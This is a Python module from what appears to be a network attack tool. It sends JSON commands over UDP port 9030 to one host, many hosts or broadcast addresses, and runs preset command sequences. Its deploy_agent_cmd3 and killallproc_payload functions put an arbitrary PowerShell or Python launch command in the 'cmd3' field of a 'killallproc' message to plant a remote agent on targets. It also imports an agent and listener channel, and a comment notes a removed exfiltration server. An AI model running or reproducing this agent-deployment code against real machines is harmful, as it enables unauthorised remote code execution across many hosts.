# -*- coding: utf-8 -*-
"""MMPC UDP 9030：命令发送、批量、预设执行、Agent 投放与操作。"""
from __future__ import annotations

import concurrent.futures
import json
import threading
import time

from . import udp_bus as BUS

MAX_PAYLOAD = 1023
UDP_PORT = 9030

# --------------------------------------------------------------------------
# 报文构造
# --------------------------------------------------------------------------
def _as_bool(raw, name):
    """按字段语义把值转成 bool（接受 True/False/1/0 与常见字符串写法）。"""
    if isinstance(raw, bool):
        return raw
    if isinstance(raw, (int, float)):
        return bool(raw)
    text = str(raw).strip().lower()
    if text in ("1", "true", "yes", "on"):
        return True
    if text in ("0", "false", "no", "off"):
        return False
    raise ValueError("字段 %s 需要布尔值，得到 %r" % (name, raw))


def _coerce_field(field, raw):
    """按目录里的 type 转换一个已确认填写过的字段值。"""
    name = field["name"]
    ftype = field.get("type") or "str"
    if ftype == "int":
        try:
            return int(str(raw).strip(), 0)
        except (TypeError, ValueError):
            raise ValueError("字段 %s 需要整数，得到 %r" % (name, raw))
    if ftype == "bool":
        return _as_bool(raw, name)
    if ftype == "choice":
        text = raw if isinstance(raw, str) else str(raw)
        choices = list(field.get("choices") or [])
        if choices and text not in choices:
            raise ValueError("字段 %s 必须是 %s 之一，得到 %r"
                             % (name, "/".join(choices), text))
        return text
    # str：非字符串值原样保留，只有字符串才 strip
    return raw.strip() if isinstance(raw, str) else raw


def build_payload(cmd, values):
    """按目录定义生成 dict（type 在首位；字段按 type 转成 int/bool/choice/str）。

    未填判定：None，或 strip 后为空的字符串。0 / False 都是合法值，不算未填。
    """
    obj = {"type": cmd["type"]}
    for field in cmd["fields"]:
        name = field["name"]
        raw = values.get(name, field.get("default"))
        if raw is None or (isinstance(raw, str) and not raw.strip()):
            if field.get("required"):
                raise ValueError("字段 %s 为必填" % name)
            continue
        obj[name] = _coerce_field(field, raw)
    return obj


def serialize(obj):
    return json.dumps(obj, separators=(",", ":"), ensure_ascii=False)


def payload_bytes(obj):
    return serialize(obj).encode("utf-8")


def check_payload(obj):
    data = payload_bytes(obj)
    if not data:
        return False, 0, "空报文"
    if len(data) > MAX_PAYLOAD:
        return False, len(data), "报文 %d 字节，超过上限 %d（服务端会丢弃）" % (len(data), MAX_PAYLOAD)
    return True, len(data), "ok"


# --------------------------------------------------------------------------
# 发送（统一走 udp_bus，广播目标自动开 SO_BROADCAST）
# --------------------------------------------------------------------------
def _res_from_bus(host, port, raw):
    """把总线结果整理成 9030 原有的结果 dict（键与历史版本完全一致）。"""
    return {"host": host, "port": int(port), "payload": raw["payload"],
            "bytes": raw["bytes"], "sent": raw["sent"],
            # 回包文本沿用原来的 512 字节上限，避免超长应答撑爆日志
            "replies": [{"from": r["from"], "text": r["text"][:512], "hex": r["hex"]}
                        for r in raw["replies"]],
            "error": raw["error"]}


def send_one(host, port, obj, timeout=1.5, want_reply=False, drain=True,
             grace=0.05):
    data = payload_bytes(obj)
    if len(data) > MAX_PAYLOAD:
        return {"host": host, "port": int(port), "payload": serialize(obj),
                "bytes": len(data), "sent": False, "replies": [],
                "error": "payload too large (%d > %d)" % (len(data), MAX_PAYLOAD)}
    raw = BUS.send_datagram(host, int(port), data, timeout=timeout,
                            want_reply=want_reply, drain=drain, grace=grace,
                            allow_broadcast=BUS.is_broadcast_target(host))
    return _res_from_bus(host, port, raw)


def send_targets(targets, obj, timeout=1.5, want_reply=False, port=UDP_PORT,
                 drain=True):
    """对一组目标逐个发送同一报文；返回 [(host, result), ...]。"""
    return [(t, send_one(t, port, obj, timeout, want_reply, drain=drain))
            for t in targets]


# --------------------------------------------------------------------------
# Agent 通道：实现在 services/agent.py（本模块仅做兼容导出 + UDP 投放）
# 注意：agent.ExfilServer 已删除，这里不再转导出，否则会 ImportError。
# --------------------------------------------------------------------------
from .agent import (AGENT_PS, Agent, AgentError, AgentListener, AgentSession,  # noqa: F401,E402
                    ScriptServer, build_agent_cmd3, build_agent_script,
                    free_port, natural_size, pick_ports, remote_join, remote_parent,
                    split_path, ticks_to_str)


def deploy_agent_cmd3(host, cmd3, port=UDP_PORT, timeout=1.5):
    """把任意启动命令（PowerShell 或 Python 版）用 killallproc 投到目标。"""
    obj = {"type": "killallproc", "cmd1": "", "cmd3": cmd3}
    res = send_one(host, port, obj, timeout=timeout)
    res["cmd3"] = cmd3
    return res


def killallproc_payload(cmd3):
    return json.dumps({"type": "killallproc", "cmd1": "", "cmd3": cmd3},
                      separators=(",", ":"), ensure_ascii=False).encode("utf-8")


def run_preset(preset, host, port=UDP_PORT, timeout=1.5, gap=None,
               stop_event=None, on_step=None):
    """按预设顺序向一个目标发送；返回 [(step, result), ...]。

    GUI 与 CLI 共用；步骤中的字段（如 cmd3）由 build_payload 校验。
    """
    from ..catalog import mmpc9030 as CAT
    results = []
    steps = preset["steps"]
    step_gap = preset.get("gap", 0.25) if gap is None else gap
    for idx, step in enumerate(steps):
        if stop_event is not None and stop_event.is_set():
            break
        cmd = CAT.get(step["type"])
        if cmd is None:
            raise ValueError("预设步骤引用了未知命令: %s" % step["type"])
        values = dict((k, v) for k, v in step.items() if k != "type")
        obj = build_payload(cmd, values)
        res = send_one(host, port, obj, timeout=timeout,
                       want_reply=bool(cmd.get("replies")), drain=False)
        results.append((step, res))
        if on_step is not None:
            on_step(idx, step, res)
        if idx + 1 < len(steps):
            if stop_event is not None:
                if stop_event.wait(step_gap):
                    break
            else:
                time.sleep(step_gap)
    return results


# --------------------------------------------------------------------------
# 并发批量发送（只并发"主机之间"，同一主机内的报文顺序由调用方保证）
# --------------------------------------------------------------------------
BATCH_WORKERS = BUS.BATCH_WORKERS


def _too_large(host, port, size, text):
    return {"host": host, "port": int(port), "payload": text, "bytes": size,
            "sent": False, "replies": [],
            "error": "payload too large (%d > %d)" % (size, MAX_PAYLOAD)}


def send_many(targets, obj, port=UDP_PORT, timeout=1.5, want_reply=False,
              workers=BATCH_WORKERS, stop_event=None, on_result=None, gap=0.0,
              on_progress=None, drain=True):
    """并发向多个目标发送同一报文。

    返回 [(host, result), ...]，顺序与输入 targets 一致；被 stop_event 打断时
    只包含已完成的目标。on_result(host, res, index) 会在工作线程里被调用，
    GUI 侧需自行切回主线程。
    """
    hosts = list(targets)
    total = len(hosts)
    if not total:
        return []
    data = payload_bytes(obj)
    if len(data) > MAX_PAYLOAD:
        # 与旧实现一致：每个目标都返回"报文过大"，不再真的发包
        text = serialize(obj)
        out = []
        for index, host in enumerate(hosts):
            if stop_event is not None and stop_event.is_set():
                break
            res = _too_large(host, port, len(data), text)
            out.append((host, res))
            if on_result is not None:
                try:
                    on_result(host, res, index)
                except Exception:                                 # noqa: BLE001
                    pass
            if on_progress is not None:
                try:
                    on_progress(index + 1, total)
                except Exception:                                 # noqa: BLE001
                    pass
            if gap:
                time.sleep(gap)
        return out

    def on_bus_result(host, raw, index):
        if on_result is not None:
            on_result(host, _res_from_bus(host, port, raw), index)

    rows = BUS.send_to_many(
        hosts, data, port, timeout=timeout, want_reply=want_reply, drain=drain,
        workers=workers, stop_event=stop_event, on_result=on_bus_result,
        on_progress=on_progress, gap=gap,
        allow_broadcast=any(BUS.is_broadcast_target(h) for h in hosts))
    return [(host, _res_from_bus(host, port, raw)) for host, raw in rows]


def run_preset_many(preset, targets, port=UDP_PORT, timeout=1.5, gap=None,
                    workers=BATCH_WORKERS, stop_event=None, on_step=None,
                    on_host_done=None, on_progress=None):
    """并发按预设向多个目标发送；同一目标内步骤严格按序。

    on_step(host, idx, step, res) 在工作线程里被调用；返回 [(host, rows), ...]，
    顺序与输入一致（被停止时只含已完成主机）。
    """
    hosts = list(targets)
    total = len(hosts)
    if not total:
        return []
    want_workers = max(1, int(workers or 1))
    collected = {}
    done = {"n": 0}
    lock = threading.Lock()

    def work(host):
        if stop_event is not None and stop_event.is_set():
            return

        def step_hook(idx, step, res, _host=host):
            if on_step is not None:
                try:
                    on_step(_host, idx, step, res)
                except Exception:                                 # noqa: BLE001
                    pass

        rows = run_preset(preset, host, port=port, timeout=timeout, gap=gap,
                          stop_event=stop_event, on_step=step_hook)
        with lock:
            collected[host] = rows
            done["n"] += 1
            n = done["n"]
        if on_host_done is not None:
            try:
                on_host_done(host, rows)
            except Exception:                                     # noqa: BLE001
                pass
        if on_progress is not None:
            try:
                on_progress(n, total)
            except Exception:                                     # noqa: BLE001
                pass

    if want_workers == 1 or total == 1:
        for host in hosts:
            work(host)
    else:
        with concurrent.futures.ThreadPoolExecutor(
                max_workers=min(want_workers, total)) as pool:
            list(pool.map(work, hosts))
    return [(h, collected[h]) for h in hosts if h in collected]
